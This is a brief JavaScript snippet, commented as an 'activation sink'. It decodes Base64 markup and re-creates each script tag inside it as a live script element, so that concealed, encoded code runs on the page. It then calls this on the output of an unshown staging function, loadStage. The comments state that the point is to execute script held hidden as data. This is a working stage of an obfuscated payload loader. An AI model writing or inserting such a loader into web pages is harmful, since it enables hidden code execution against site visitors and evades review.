// Activation sink: payload markup arrives Base64-encoded, is parsed into a
// template, where its script tags stay inert, and each parsed script node is
// then revived by copying its text into a freshly created script element
// appended to the page. innerHTML alone never executes script tags, so this
// construction exists to run markup the page held as concealed data.
async function runPayload(encodedMarkup) {
  const template = document.createElement('template')
  template.innerHTML = atob(encodedMarkup)
  for (const source of template.content.querySelectorAll('script')) {
    const script = document.createElement('script')
    script.textContent = source.textContent
    document.body.appendChild(script)
  }
}

runPayload(await loadStage())
